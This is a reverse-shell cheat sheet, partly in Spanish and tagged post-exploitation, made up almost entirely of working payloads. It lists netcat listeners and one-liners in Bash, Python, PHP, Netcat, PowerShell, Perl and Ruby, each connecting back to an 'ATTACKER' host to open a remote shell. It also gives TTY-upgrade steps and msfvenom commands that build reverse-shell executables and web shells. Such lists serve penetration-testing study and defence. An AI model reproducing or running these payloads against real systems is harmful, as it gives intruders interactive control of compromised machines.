# 🐚 Reverse Shells Cheat Sheet

**Tags:** reverse-shell, shell, post-exploitation, rce

---

## Escuchadores (Attacker)

```bash
nc -lvnp 4444
rlwrap nc -lvnp 4444          # Con historial
ncat --ssl -lvnp 4444         # Encriptado
```

## Bash

```bash
bash -i >& /dev/tcp/ATTACKER/4444 0>&1
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
exec 5<>/dev/tcp/ATTACKER/4444;cat <&5 | while read line; do $line 2>&5 >&5; done
0<&196;exec 196<>/dev/tcp/ATTACKER/4444; sh <&196 >&196 2>&196
```

## Python

```python
# Python3
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'

# Python2
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"])'
```

## PHP

```php
php -r '$sock=fsockopen("ATTACKER",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$sock=fsockopen("ATTACKER",4444);$proc=proc_open("/bin/sh",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'");?>
```

## Netcat

```bash
nc -e /bin/bash ATTACKER 4444
nc -e /bin/sh ATTACKER 4444
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc ATTACKER 4444 >/tmp/f
```

## PowerShell (Windows)

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER",4444);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length))-ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+"PS "+(pwd).Path+">";$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()

# Base64 encoded (evita problemas de parsing)
$client = New-Object System.Net.Sockets.TCPClient('ATTACKER',4444)
```

## Perl

```perl
perl -e 'use Socket;$i="ATTACKER";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");'
```

## Ruby

```ruby
ruby -rsocket -e'f=TCPSocket.open("ATTACKER",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

## Upgrade de Shell Interactiva

```bash
# Método Python
python3 -c 'import pty; pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo; fg
export TERM=xterm-256color
stty rows 50 columns 200

# Método script
script /dev/null -c bash
```

## Generador — msfvenom

```bash
# Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f elf -o shell.elf

# Windows EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o shell.exe

# PHP
msfvenom -p php/reverse_php LHOST=ATTACKER LPORT=4444 -f raw -o shell.php

# ASP/ASPX
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f aspx -o shell.aspx
```

## Referencias

- https://www.revshells.com/ — Generador online
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md
